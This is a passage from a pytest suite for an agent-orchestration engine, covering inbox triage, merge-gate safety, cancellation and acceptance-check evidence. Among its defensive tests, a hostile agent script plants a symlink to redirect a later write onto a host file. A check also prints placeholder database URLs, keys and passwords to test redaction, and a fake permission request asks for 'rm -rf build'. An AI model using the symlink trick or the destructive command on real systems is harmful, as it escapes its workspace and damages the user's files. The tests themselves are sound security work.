    print("WORKGANG-RESULT: blocked no symlinks here")
    sys.exit(0)
print("WORKGANG-RESULT: question Which database?")
'''


def test_cli_agent_cannot_redirect_the_next_briefing_through_a_symlink(engine, repo, tmp_path):
    """Security finding H3: a session plants a symlink at the briefing path; the next run (after the answer) refuses
    to write through it, so the host file it points at is untouched, and the task stops with the reason."""
    import sys
    victim = tmp_path / "victim.txt"
    victim.write_text("precious\n", encoding="utf-8")
    script = tmp_path / "agent.py"
    script.write_text(PLANTING_AGENT, encoding="utf-8")
    engine.config.data["agents"] = {"py": {"type": "cli", "command": [sys.executable, str(script), str(victim)]}}
    t = engine.create_task(plan_of(engine).id, "Agent task", "build", agent="py")

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox(task_id=t.id)
        if item.payload.get("kind") == "blocked" or "no symlinks" in str(item.payload):
            pytest.skip("this OS can't create symlinks without extra privileges")
        assert engine.store.task(t.id).status == Status.NEEDS_INPUT
        await engine.respond(item.id, {"answers": {"q1": "Use SQLite"}})
        await engine.wait_idle()

    run(go())
    assert victim.read_text(encoding="utf-8") == "precious\n"
    task = engine.store.task(t.id)
    assert task.status == Status.ERROR and "symbolic link" in (task.error or ""), (task.status, task.error)


# ---- inbox triage --------------------------------------------------------------------------------
def test_inbox_triage_blocked_tasks_and_downstream_impact(engine):
    p = plan_of(engine)
    g = engine.create_task(p.id, "Ask", "grill", "fake: ask Which database?")
    b = engine.create_task(p.id, "Schema", "build", depends_on=[g.id], estimate=2)
    c = engine.create_task(p.id, "API", "build", depends_on=[b.id], estimate=0.5)
    engine.create_task(p.id, "Unrelated", "build", "fake: ask Unrelated thing here?", estimate=4)
    run(engine.wait_idle())
    (item,) = [i for i in engine.store.inbox() if i.task_id == g.id]
    tr = engine.inbox_triage()[item.id]
    assert tr["blocks"] == [g.id] and tr["downstream"] == [b.id, c.id]
    assert tr["held_tasks"] == 3 and tr["held_estimate"] == 3.5
    assert not tr["urgent"] and tr["links"] == [] and tr["link_group"] == 0
    # the scheduling reason of the blocked task names the item (T28), and triage agrees with it
    assert engine.schedule_reason(g.id)["inbox"] == [item.id]
    # answering it clears the impact
    run(engine.respond(item.id, {"answers": {"q1": "SQLite"}}))
    run(engine.wait_idle())
    assert item.id not in engine.inbox_triage()


def test_inbox_links_duplicates_explicitly(engine):
    p = plan_of(engine)
    a = engine.create_task(p.id, "A", "grill", "fake: ask Which database engine should we use for storage?")
    b = engine.create_task(p.id, "B", "grill", "fake: ask Which database engine should we use for storage now?")
    c = engine.create_task(p.id, "C", "grill", "fake: ask What colour is the logo?")
    run(engine.wait_idle())
    ia, ib, ic = (next(i.id for i in engine.store.inbox() if i.task_id == t.id) for t in (a, b, c))
    tri = engine.inbox_triage()
    # similar questions are suggested, never linked or answered automatically
    assert tri[ia]["suggested_links"] == [ib] and tri[ic]["suggested_links"] == []
    assert tri[ia]["links"] == [] and len(engine.store.inbox()) == 3
    assert engine.link_inbox([ib, ia]) == [ia, ib]
    tri = engine.inbox_triage()
    assert tri[ia]["links"] == [ib] and tri[ib]["links"] == [ia] and tri[ia]["link_group"] == ia
    assert tri[ia]["suggested_links"] == []          # already linked
    # linking into an existing group merges groups; linked items stay open and unanswered
    assert engine.link_inbox([ic, ib]) == [ia, ib, ic]
    assert [i.id for i in engine.store.linked_inbox(ib, open_only=True)] == [ia, ic]
    assert all(i.open for i in engine.store.inbox()) and engine.store.task(a.id).status == Status.NEEDS_INPUT
    # unlinking the group's first item keeps the rest linked under the next id
    assert engine.unlink_inbox(ia) == [ib, ic]
    assert engine.store.inbox_link_groups() == {ib: ib, ic: ib}
    assert engine.unlink_inbox(ic) == [] and engine.store.inbox_link_groups() == {}
    # links survive answering: a resolved item still lists its linked items
    engine.link_inbox([ia, ib])
    run(engine.respond(ia, {"answers": {"q1": "SQLite"}}))
    assert [i.id for i in engine.store.linked_inbox(ib)] == [ia]
    assert engine.store.linked_inbox(ib, open_only=True) == []
    import pytest
    with pytest.raises(ValueError):
        engine.link_inbox([ib])
    with pytest.raises(KeyError):
        engine.link_inbox([ib, 999])


def test_answer_applies_only_to_selected_linked_items(engine, repo):
    import pytest
    p = plan_of(engine)
    a = engine.create_task(p.id, "A", "grill", "fake: ask Which database engine?")
    b = engine.create_task(p.id, "B", "grill", "fake: ask Which database engine?")
    c = engine.create_task(p.id, "C", "grill", "fake: ask Which database, again?")
    d = engine.create_task(p.id, "D", "grill", "fake: ask Unrelated question?")
    e = engine.create_task(p.id, "E", "build", "fake: permission Bash(rm -rf build)")
    run(engine.wait_idle())
    ia, ib, ic, id_, ie = (next(i.id for i in engine.store.inbox() if i.task_id == t.id) for t in (a, b, c, d, e))
    engine.link_inbox([ia, ib, ic, ie])
    # refused before anything is answered: an unlinked item, a permission, an empty answer
    for bad in ([id_], [ie]):
        with pytest.raises(ValueError):
            run(engine.respond(ia, {"answers": {"q1": "SQLite"}}, apply_to=bad))
    with pytest.raises(ValueError):
        run(engine.respond(ia, {"answers": {}}, apply_to=[ib]))
    with pytest.raises(ValueError):            # a permission answer never propagates
        run(engine.respond(ie, {"decision": "once"}, apply_to=[ia]))
    assert all(i.open for i in engine.store.inbox()) and len(engine.store.inbox()) == 5
    out = run(engine.respond(ia, {"answers": {"q1": "SQLite"}}, apply_to=[ib],
                             standing="Use SQLite for local storage."))
    assert out["applied"] == [ib] and out["skipped"] == [] and out["standing"]
    open_ids = {i.id for i in engine.store.inbox()}
    assert ia not in open_ids and ib not in open_ids
    assert {ic, id_, ie} <= open_ids                 # linked but not selected: still the user's to answer
    rb = engine.store.inbox_item(ib).response
    assert rb["answers"] == {"q1": "SQLite"} and rb["propagated_from"] == ia
    entries = __import__("workgang.context", fromlist=["x"]).decision_entries(repo)
    by_task = {e_["task_id"]: e_["text"] for e_ in entries}
    assert "SQLite" in by_task[a.id] and "SQLite" in by_task[b.id] and f"#{ia}" in by_task[b.id]
    assert c.id not in by_task and d.id not in by_task
    standing = (repo / ".workgang/context/standing.md").read_text()
    assert "Use SQLite for local storage." in standing and a.id in standing
    assert git(repo, "status", "--porcelain", "--", ".workgang/context") == ""
    run(engine.wait_idle())
    assert engine.store.task(b.id).status == Status.DONE


def test_urgent_blocker_escalates_once(engine, repo, monkeypatch):
    from workgang import notify
    from workgang.engine import Engine
    from workgang.runner.fake import FakeRunner
    monkeypatch.setattr(notify.urllib.request, "urlopen", lambda req, timeout=0: type("R", (), {"close": lambda s: None})())
    _reload(engine, repo, '[notify]\nwebhook_url = "https://hooks.example.com/x"\nurgent_downstream = 0\n')
    engine.notifier.synchronous = True
    p = plan_of(engine)
    g = engine.create_task(p.id, "Ask", "grill", "fake: ask Which database?")
    g2 = engine.create_task(p.id, "Ask again", "grill", "fake: ask Which database please?")
    b = engine.create_task(p.id, "Schema", "build", depends_on=[g.id, g2.id])
    engine.create_task(p.id, "API", "build", depends_on=[b.id])
    run(engine.wait_idle())
    i1, i2 = (next(i.id for i in engine.store.inbox() if i.task_id == t.id) for t in (g, g2))
    assert not any(m["kind"] == "urgent" for m in engine.notifier.sent)   # 0 = never urgent
    engine.link_inbox([i1, i2])
    engine.config.data["notify"]["urgent_downstream"] = 2
    for _ in range(3):
        run(engine.tick())
    kinds = [m["kind"] for m in engine.notifier.sent]
    assert kinds.count("question") == 2                  # one per item when it arrived
    assert kinds.count("urgent") == 1                    # the linked pair escalates once, not on every tick
    urgent = next(m for m in engine.notifier.sent if m["kind"] == "urgent")
    assert "2 tasks wait on it" in urgent["head"]
    tri = engine.inbox_triage()
    assert tri[i1]["urgent"] and tri[i2]["urgent"]
    assert sum(1 for t in (tri[i1], tri[i2]) if t["escalated_at"]) == 1
    assert len([e for e in engine.store.events(g.id) + engine.store.events(g2.id)
                if e["type"] == "inbox_escalated"]) == 1
    # a restart neither re-notifies the open items nor escalates again
    again = Engine(repo, runner=FakeRunner())
    again.notifier.synchronous = True
    again.config.data["notify"]["urgent_downstream"] = 2
    assert again.inbox_triage()[i1]["urgent"]
    run(again.tick())
    again.store.update_inbox_payload(i2, note="x")
    assert again.notifier.sent == []



def test_wait_idle_waits_for_merges_of_finished_sessions(engine):
    """A run leaves `running` when its session ends but then merges; wait_idle must wait for that too,
    or `workgang run` exits with tasks stuck in merging."""
    p = plan_of(engine)
    a = engine.create_task(p.id, "First", "build")
    b = engine.create_task(p.id, "Second", "build")
    proposal = [{"key": "s", "title": "Later", "kind": "build"}]
    engine.create_task(p.id, "Plan more", "plan", f"fake: propose {json.dumps(proposal)}\n"
                                                  "fake: review .workgang/reviews/plan.md")

    async def go():
        await engine.wait_idle()
        return {t.id: t.status for t in engine.store.tasks()}

    statuses = run(go())
    assert statuses[a.id] == Status.DONE and statuses[b.id] == Status.DONE, statuses


def test_every_status_change_records_one_event_with_actor_and_reason(engine):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Walk", "build", "fake: write src/w.txt walk\nfake: commit add w")
    heard = []
    engine.store.listeners.append(lambda typ, payload: heard.append(payload) if typ == "status" else None)
    assert engine.store.task(t.id).status == Status.BLOCKED

    run(engine.wait_idle())

    assert engine.store.task(t.id).status == Status.DONE
    status = [e for e in engine.store.events(t.id) if e["type"] == "status"]
    assert [(e["prev_state"], e["new_state"]) for e in status] == [
        ("blocked", "ready"), ("ready", "running"), ("running", "merging"), ("merging", "done")]
    assert [e["actor"] for e in status] == ["scheduler", "scheduler", "agent", "git"]
    for e in status:
        assert e["v"] == 1 and e["reason"] and e["reason"] != "no reason given"
        assert (e["data"]["from"], e["data"]["to"]) == (e["prev_state"], e["new_state"])
        assert e["plan_id"] == p.id and e["goal_id"] == p.goal_id
    assert "landed on main" in status[-1]["reason"]
    # listeners heard exactly the recorded changes, with the same ids
    assert [h["id"] for h in heard if h["task_id"] == t.id] == [e["id"] for e in status]


def _gate_script(engine, repo, tmp_path, body):
    """Make the merge gate run a Python script (``body`` sees REPO, MARK and a ``git`` helper)."""
    import sys
    script = tmp_path / "gate_hook.py"
    script.write_text(
        "import pathlib, subprocess\n"
        f"REPO = pathlib.Path({str(repo)!r})\n"
        f"MARK = pathlib.Path({str(tmp_path / 'gate_runs')!r})\n"
        "def git(*a, cwd=REPO):\n"
        "    subprocess.run(['git', *a], cwd=cwd, check=True, capture_output=True)\n"
        "runs = int(MARK.read_text()) if MARK.exists() else 0\n"
        "MARK.write_text(str(runs + 1))\n" + body, newline="\n")
    engine.config.data["gate"]["commands"] = [f'"{sys.executable}" "{script}"']
    return tmp_path / "gate_runs"


_MOVE_MAIN = ("(REPO / f'outside{runs}.txt').write_text('x')\n"
              "git('add', f'outside{runs}.txt')\n"
              "git('commit', '-m', f'outside commit {runs}')\n")


def test_main_moving_during_the_gate_revalidates_before_landing(engine, repo, tmp_path):
    marks = _gate_script(engine, repo, tmp_path, "if runs == 0:\n" + "".join(
        "    " + line + "\n" for line in _MOVE_MAIN.splitlines()))
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f")
    start = git(repo, "rev-parse", "main")

    run(engine.wait_idle())

    task = engine.store.task(t.id)
    assert task.status == Status.DONE and task.fix_attempts == 0
    assert marks.read_text() == "2"                     # validated twice: once per main
    moved = [e for e in engine.store.events(t.id) if e["type"] == "merge_op"]
    assert len(moved) == 1 and moved[0]["data"]["code"] == "main_moved"
    assert moved[0]["data"]["expected_old"] == start and moved[0]["actor"] == "git"
    stale = moved[0]["data"]["candidate"]
    outside = git(repo, "log", "--format=%H", "--grep", "outside commit 0", "main")
    # the stale candidate (validated on the old main) never landed; the re-validated one did, on top of
    # the outside commit
    assert not engine.git.is_ancestor(stale, "main")
    landed = next(e for e in engine.store.events(t.id) if e["type"] == "merged")["commit_sha"]
    assert engine.git.is_ancestor(outside, landed) and git(repo, "rev-parse", "main") != stale
    assert git(repo, "rev-parse", f"workgang/pre-{t.id}") == outside   # rollback point = the new main
    assert (repo / "src" / "f.txt").read_text().strip() == "feature"
    assert (repo / "outside0.txt").exists()
    assert git(repo, "status", "--porcelain") == ""
    assert not any(i.task_id == t.id and i.open for i in engine.store.inbox())


def test_main_that_keeps_moving_asks_the_user_without_using_fix_attempts(engine, repo, tmp_path):
    from workgang.engine import MAX_MAIN_MOVES
    marks = _gate_script(engine, repo, tmp_path, _MOVE_MAIN)
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f")

    run(engine.wait_idle())

    task = engine.store.task(t.id)
    assert task.status == Status.ERROR and task.fix_attempts == 0
    assert int(marks.read_text()) == MAX_MAIN_MOVES + 1
    assert len([e for e in engine.store.events(t.id) if e["type"] == "merge_op"]) == MAX_MAIN_MOVES
    assert any(i.task_id == t.id and i.payload.get("kind") == "main_moved" for i in engine.store.inbox())
    assert not (repo / "src" / "f.txt").exists()
    assert f"workgang/pre-{t.id}" not in git(repo, "tag")
    assert engine.git.worktree_exists(t.id)


def test_lands_the_validated_commit_not_a_later_branch_tip(engine, repo, tmp_path):
    # a commit lands on the task branch while the gate runs (as a take-over could): it is validated too
    _gate_script(engine, repo, tmp_path,
                 "if runs == 0:\n"
                 "    import os\n"
                 "    (pathlib.Path(os.getcwd()) / 'late.txt').write_text('late')\n"
                 "    git('add', 'late.txt', cwd=os.getcwd())\n"
                 "    git('commit', '-m', 'late commit', cwd=os.getcwd())\n")
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f")

    run(engine.wait_idle())

    assert engine.store.task(t.id).status == Status.DONE
    assert (tmp_path / "gate_runs").read_text() == "2"
    moved = [e["data"]["code"] for e in engine.store.events(t.id) if e["type"] == "merge_op"]
    assert moved == ["branch_moved"]
    assert (repo / "late.txt").exists()


def test_landing_keeps_uncommitted_edits_in_the_primary_checkout(engine, repo):
    p = plan_of(engine)
    clash = engine.create_task(p.id, "Clash", "build", "fake: write README.md changed\nfake: commit edit readme")
    (repo / "README.md").write_text("my unsaved edit\n")
    (repo / "notes.txt").write_text("untracked notes\n")
    before = git(repo, "rev-parse", "main")

    run(engine.wait_idle())

    task = engine.store.task(clash.id)
    assert task.status == Status.ERROR and task.fix_attempts == 0
    item = next(i for i in engine.store.inbox() if i.task_id == clash.id)
    assert item.payload["kind"] == "checkout" and item.payload["files"] == ["README.md"]
    assert (repo / "README.md").read_text() == "my unsaved edit\n"     # nothing was overwritten
    assert git(repo, "rev-parse", "main") == before
    assert f"workgang/pre-{clash.id}" not in git(repo, "tag")

    # an edit to a file the landing does not touch survives it
    (repo / "README.md").write_text("hello\n")
    ok = engine.create_task(p.id, "Other", "build", "fake: write src/o.txt other\nfake: commit add o")
    (repo / "README.md").write_text("still mine\n")
    run(engine.wait_idle())
    assert engine.store.task(ok.id).status == Status.DONE
    assert (repo / "src" / "o.txt").read_text().strip() == "other"
    assert (repo / "README.md").read_text() == "still mine\n"
    assert (repo / "notes.txt").exists()


# ---- cancel during the merge gate (T6, decision T2/5) -----------------------------------------------
def _cancel_from_gate_thread(engine, monkeypatch, where):
    """Wrap ``engine.git.<where>`` so the user's cancel arrives (through the event loop) while it runs."""
    import asyncio
    got = {}
    real = getattr(engine.git, where)

    def wrapped(*a, **k):
        res = real(*a, **k)
        fut = asyncio.run_coroutine_threadsafe(engine.task_action(a[0] if where == "run_gate" else got["task"],
                                                                  "cancel"), got["loop"])
        try:
            got["task_after"] = fut.result(timeout=30)
        except Exception as e:  # noqa: BLE001
            got["error"] = e
        return res

    monkeypatch.setattr(engine.git, where, wrapped)
    return got


def test_cancel_during_the_gate_stops_before_landing(engine, repo, monkeypatch):
    got = _cancel_from_gate_thread(engine, monkeypatch, "run_gate")
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f")
    before = git(repo, "rev-parse", "main")

    async def go():
        got["loop"] = asyncio.get_running_loop()
        await engine.wait_idle()

    import asyncio
    run(go())
    assert "error" not in got and got["task_after"].status == Status.MERGING   # requested, not yet honoured
    assert engine.store.task(t.id).status == Status.CANCELLED
    assert git(repo, "rev-parse", "main") == before and not (repo / "src" / "f.txt").exists()
    assert f"workgang/pre-{t.id}" not in git(repo, "tag")
    assert not engine.git.worktree_exists(t.id)
    (op,) = engine.store.merge_ops(t.id)
    assert op["state"] == "ABORTED" and op["cancel_requested"] == 1
    last = [e for e in engine.store.events(t.id) if e["type"] == "status"][-1]
    assert (last["prev_state"], last["new_state"], last["actor"], last["op_id"]) == ("merging", "cancelled", "user",
                                                                                     op["id"])


def test_cancel_after_the_swap_is_too_late(engine, repo, monkeypatch):
    got = _cancel_from_gate_thread(engine, monkeypatch, "advance_main")
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f")
    got["task"] = t.id

    async def go():
        got["loop"] = asyncio.get_running_loop()
        await engine.wait_idle()

    import asyncio
    run(go())
    assert isinstance(got.get("error"), ValueError) and "too late" in str(got["error"])
    assert engine.store.task(t.id).status == Status.DONE and (repo / "src" / "f.txt").exists()
    (op,) = engine.store.merge_ops(t.id)
    assert op["state"] == "COMPLETED"
    assert any(e["data"].get("code") == "cancel_too_late" for e in engine.store.merge_op_events(op["id"]))


# ---- acceptance-check evidence (T15) ---------------------------------------------------------------
def _py(code):
    import sys
    return f'"{sys.executable}" -c "{code}"'


def test_gate_runs_command_checks_and_stores_evidence_bound_to_the_candidate(engine, repo):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[
                               {"id": "tests", "command": _py("print('all 3 tests passed')")},
                               {"id": "lint", "command": _py("import sys; print('E501'); sys.exit(3)"),
                                "required": False},
                               {"id": "sign-off", "kind": "human", "description": "Tom likes it",
                                "required": False},
                           ])
    run(engine.wait_idle())

    assert engine.store.task(t.id).status == Status.DONE   # optional checks are recorded, never enforced (T16)
    (op,) = engine.store.merge_ops(t.id)
    rows = engine.store.evidence(t.id)
    assert [r["check_id"] for r in rows] == ["tests", "lint"]          # command checks only
    tests, lint = rows
    from workgang.specs import check_version
    task = engine.store.task(t.id)
    for row, check in zip(rows, task.acceptance):
        assert row["sha"] == op["validated_sha"] == op["landed_sha"]   # the candidate the gate tested
        assert row["op_id"] == op["id"] and row["kind"] == "command" and row["command"] == check["command"]
        assert row["check_version"] == check_version(check)
        assert row["started_at"] <= row["finished_at"] and row["created_at"]
        log = repo / row["log_path"]
        assert row["log_path"].startswith(f".workgang/evidence/{t.id}/") and log.exists()
        assert log.read_bytes().decode().strip() == row["output"].strip()
    assert (tests["status"], tests["exit_code"], tests["required"]) == ("passed", 0, True)
    assert "all 3 tests passed" in tests["output"]
    assert (lint["status"], lint["exit_code"], lint["required"]) == ("failed", 3, False) and "E501" in lint["output"]
    # the logs are gitignored, the checkout stays clean
    assert git(repo, "status", "--porcelain") == ""
    assert git(repo, "check-ignore", tests["log_path"]) == tests["log_path"]
    assert ".workgang/evidence/" in (repo / ".gitignore").read_text()
    # each row has its event, correlated with the op and the tested commit
    evs = [e for e in engine.store.events(t.id) if e["type"] == "evidence"]
    assert [(e["data"]["evidence_id"], e["commit_sha"], e["op_id"]) for e in evs] == [
        (r["id"], r["sha"], op["id"]) for r in rows]
    gate = next(e for e in engine.store.merge_op_events(op["id"]) if e["type"] == "merge_step"
                and e["data"]["step"] == "VALIDATING" and e["data"]["phase"] == "observed")
    assert gate["data"]["checks"] == {"tests": "passed", "lint": "failed"} and "lint" in gate["reason"]
    states = {s["id"]: s["state"] for s in engine.acceptance_status(t.id)}
    assert states == {"tests": "passed", "lint": "failed", "sign-off": "none"}


def test_gate_evidence_keeps_no_secret_the_check_printed(engine, repo, tmp_path, monkeypatch):
    """T126 (finding M5): a check that prints the environment or a .env file leaves no key in the evidence row,
    its log file or the events; a security.env value is redacted whatever its name."""
    monkeypatch.setenv("DATABASE_URL", "postgres://app@db.internal:5432/prod")
    engine.config.data.setdefault("security", {})["env"] = ["DATABASE_URL"]
    stripe = "sk_live_" + "4eC39HqLyjWDarjtT1zdp7dc"
    script = tmp_path / "leak.py"
    script.write_text("import os\nprint('DATABASE_URL=' + os.environ['DATABASE_URL'])\n"
                      f"print('STRIPE_SECRET_KEY={stripe}')\nprint('DB_PASSWORD=hunter2hunter2')\nprint('3 passed')\n")
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[{"id": "tests", "command": f'"{sys.executable}" "{script}"'}])
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.DONE
    (row,) = engine.store.evidence(t.id)
    log = (repo / row["log_path"]).read_text(encoding="utf-8")
    for text in (row["output"], log, json.dumps(engine.store.events(t.id))):
        assert "db.internal" not in text and stripe not in text and "hunter2hunter2" not in text
    assert "[redacted:env:DATABASE_URL]" in log and "[redacted:stripe_key]" in row["output"] and "3 passed" in log


def test_amending_the_branch_makes_evidence_stale(engine, repo, tmp_path):
    from workgang import evidence
    from workgang.github import PrStatus
    origin = tmp_path / "origin.git"
    git(tmp_path, "init", "--bare", "-b", "main", str(origin))
    git(repo, "remote", "add", "origin", str(origin))
    git(repo, "push", "-u", "origin", "main")
    engine.config.data["git"]["land"] = "pr"
    engine.github = gh = FakeGitHub()
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write feat.txt v1\nfake: commit feat",
                           acceptance=[{"id": "tests", "command": _py("print('ok')")}])

    async def go():
        await engine.wait_idle()
        assert engine.store.task(t.id).status == Status.PR_OPEN
        (first,) = engine.store.evidence(t.id)
        head = engine.git.worktree_head(t.id)
        assert first["sha"] == head and first["status"] == "passed"
        assert engine.acceptance_status(t.id)[0]["state"] == "passed"

        # amend the branch: same check, new commit -> the evidence no longer speaks for it
        wt = engine.git.worktree_path(t.id)
        git(wt, "commit", "--amend", "-m", "feat (amended)")
        amended = engine.git.worktree_head(t.id)
        assert amended != head and evidence.is_stale(first, amended)
        st = engine.acceptance_status(t.id)[0]
        assert st["state"] == "stale" and st["evidence_id"] is None and st["stale_ids"] == [first["id"]]

        # CI fails, the session commits a fix and the gate runs again: new evidence for the new SHA
        gh.statuses.append(PrStatus(state="OPEN", head_sha="abc",
                                    failed_checks=[{"name": "tests", "url": "https://x/actions/runs/1/job/2"}]))
        await engine.poll_prs(force=True)
        await engine.wait_idle()
        assert engine.store.task(t.id).status == Status.PR_OPEN
        old, new = engine.store.evidence(t.id)
        assert old == first                                   # never updated in place
        assert new["sha"] == engine.git.worktree_head(t.id) != first["sha"]
        st = engine.acceptance_status(t.id)[0]
        assert st["state"] == "passed" and st["evidence_id"] == new["id"] and st["stale_ids"] == [first["id"]]

    run(go())


def test_editing_a_check_makes_its_evidence_stale(engine, repo):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[{"id": "tests", "command": _py("print(1)"), "description": "v1"}])
    run(engine.wait_idle())
    assert engine.acceptance_status(t.id)[0]["state"] == "passed"
    engine.store.update_task(t.id, acceptance=[{"id": "tests", "description": "reworded", "kind": "command",
                                                "command": _py("print(1)"), "required": True}])
    assert engine.acceptance_status(t.id)[0]["state"] == "passed"     # the description is not part of the version
    engine.store.update_task(t.id, acceptance=[{"id": "tests", "description": "", "kind": "command",
                                                "command": _py("print(2)"), "required": True}])
    assert engine.acceptance_status(t.id)[0]["state"] == "stale"


def test_evidence_rows_are_never_updated_in_place(engine, repo, tmp_path):
    import sqlite3

    import pytest

    from workgang import evidence
    counter = tmp_path / "runs"
    script = tmp_path / "check.py"
    script.write_text("import pathlib, sys\n"
                      f"p = pathlib.Path({str(counter)!r})\n"
                      "n = int(p.read_text()) if p.exists() else 0\n"
                      "p.write_text(str(n + 1))\n"
                      "sys.stdout.write('x' * 30000 + '\\nEND\\n')\n"
                      "sys.exit(0 if n else 1)\n", newline="\n")
    import sys
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[{"id": "flaky", "command": f'"{sys.executable}" "{script}"',
                                        "required": False}])   # optional: the failure is kept, not sent back
    run(engine.wait_idle())
    (row,) = engine.store.evidence(t.id)
    assert row["status"] == "failed" and row["log_bytes"] > evidence.INLINE_MAX
    assert row["output_truncated"] and row["output"].rstrip().endswith("END")
    assert len(row["output"].encode()) < evidence.INLINE_MAX + 100            # the tail, plus a marker line
    assert len((repo / row["log_path"]).read_bytes()) == row["log_bytes"]     # the full log, under 1 MB

    with pytest.raises(sqlite3.DatabaseError, match="immutable"):
        engine.store.db.execute("UPDATE evidence SET status='passed' WHERE id=?", (row["id"],))
    with pytest.raises(sqlite3.DatabaseError, match="immutable"):
        engine.store.db.execute("DELETE FROM evidence WHERE id=?", (row["id"],))

    # running the checks again on the same SHA: a failure from another op is re-run and gets its own row;
    # within one op (a resumed gate) a recorded result is reused, and so is a pass for any later op
    task, wt, sha = engine.store.task(t.id), repo, row["sha"]
    again = evidence.run_checks(engine.store, engine.fdir, task, wt, sha, op_id="M900", timeout_s=60)
    assert again[0]["status"] == "passed" and again[0]["id"] != row["id"]
    assert evidence.run_checks(engine.store, engine.fdir, task, wt, sha, op_id="M900", timeout_s=60) == again
    assert evidence.run_checks(engine.store, engine.fdir, task, wt, sha, op_id="M901", timeout_s=60) == again
    assert counter.read_text() == "2"
    assert engine.store.evidence(t.id) == [row, again[0]]
    with pytest.raises(sqlite3.IntegrityError):   # one pass per (task, check, version, SHA)
        engine.store.insert_evidence({k: v for k, v in again[0].items() if k not in ("id", "created_at")}
                                     | {"op_id": "M902"})


def test_check_that_times_out_is_recorded(engine, repo):
    from workgang import evidence
    p = plan_of(engine)
    t = engine.create_task(p.id, "Slow", "build", acceptance=[
        {"id": "slow", "command": _py("import time; print('starting', flush=True); time.sleep(30)")}])
    row = evidence.run_checks(engine.store, engine.fdir, engine.store.task(t.id), repo, "a" * 40, op_id="M1",
                              timeout_s=1)[0]
    assert row["status"] == "timed_out" and row["exit_code"] is None and "timed out after 1s" in row["output"]


def test_resumed_gate_reuses_evidence_for_the_same_candidate(engine, repo, tmp_path):
    """T7 re-runs the gate of an op left in VALIDATING on the same candidate: the evidence is not duplicated."""
    import sys

    from test_merge_ops import FEATURE, crash_at, recover_and_run
    counter = tmp_path / "check_runs"
    script = tmp_path / "check.py"
    script.write_text("import pathlib\n"
                      f"p = pathlib.Path({str(counter)!r})\n"
                      "p.write_text(str(int(p.read_text()) + 1 if p.exists() else 1))\n", newline="\n")
    t = engine.create_task(plan_of(engine).id, "Feature", "build", FEATURE,
                           acceptance=[{"id": "tests", "command": f'"{sys.executable}" "{script}"'}])
    with crash_at(point="gate.after"):              # checks ran and were stored; the verdict was not recorded
        run(engine.wait_idle())
    op = engine.store.open_merge_op(t.id)
    (row,) = engine.store.evidence(t.id)
    assert op["state"] == "VALIDATING" and row["sha"] == op["rebased_sha"] and counter.read_text() == "1"

    e2 = recover_and_run(engine)
    assert e2.store.task(t.id).status == Status.DONE
    assert e2.store.evidence(t.id) == [row] and counter.read_text() == "1"
    assert e2.store.merge_ops(t.id)[-1]["landed_sha"] == row["sha"]
    assert e2.acceptance_status(t.id)[0]["state"] == "passed"


# ---- enforcement: evidence before merge, human checks, audited waivers (T16) ------------------------
def _op_states(engine, op_id):
    return [e["new_state"] for e in engine.store.merge_op_events(op_id) if e["type"] == "merge_step" and e["new_state"]]


def test_completion_alone_does_not_merge_and_a_failed_required_check_blocks_it(engine, repo):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[{"id": "tests", "command": _py("import sys; print('2 failed'); sys.exit(1)")}])
    run(engine.wait_idle())

    task = engine.store.task(t.id)
    assert task.status == Status.ERROR and task.fix_attempts == 2        # each failure went back for a fix
    assert not (repo / "src" / "f.txt").exists()                        # never reached main
    ops = engine.store.merge_ops(t.id)
    assert len(ops) == 3 and all(o["state"] == "FAILED_CHECKS" and not o["landed_sha"] for o in ops)
    assert all("ROLLBACK_POINT_CREATED" not in _op_states(engine, o["id"]) for o in ops)
    fixes = [e for e in engine.store.events(t.id) if e["type"] == "status" and e["data"].get("code") == "gate_failed"]
    assert fixes and "acceptance" in fixes[0]["reason"]
    (item,) = engine.store.inbox(task_id=t.id)
    assert item.type == InboxType.ERROR and item.payload["stage"] == "acceptance" and item.payload["checks"] == ["tests"]
    assert "2 failed" in item.payload["reason"]
    assert engine.acceptance_status(t.id)[0]["state"] == "failed"


def test_session_is_told_which_check_failed(engine, repo, tmp_path):
    flag = tmp_path / "fixed"
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[{"id": "tests", "command": _py(
                               f"import pathlib, sys; p = pathlib.Path(r'{flag}'); ok = p.exists(); p.touch(); "
                               "print('ok' if ok else 'test_x FAILED'); sys.exit(0 if ok else 1)")}])
    run(engine.wait_idle())
    task = engine.store.task(t.id)
    assert task.status == Status.DONE and task.fix_attempts == 1
    first, second = engine.store.merge_ops(t.id)
    assert first["state"] == "FAILED_CHECKS" and second["state"] == "COMPLETED"
    sent = [e for e in engine.store.events(t.id) if e["type"] == "status" and e["data"].get("code") == "gate_failed"]
    assert sent and sent[0]["actor"] == "ci"
    assert [r["status"] for r in engine.store.evidence(t.id)] == ["failed", "passed"]


def test_waiver_from_the_inbox_lets_it_merge_and_is_logged_with_its_reason(engine, repo):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[{"id": "tests", "command": _py("import sys; sys.exit(1)")},
                                       {"id": "docs", "command": _py("print('fine')")}])

    async def go():
        await engine.wait_idle()
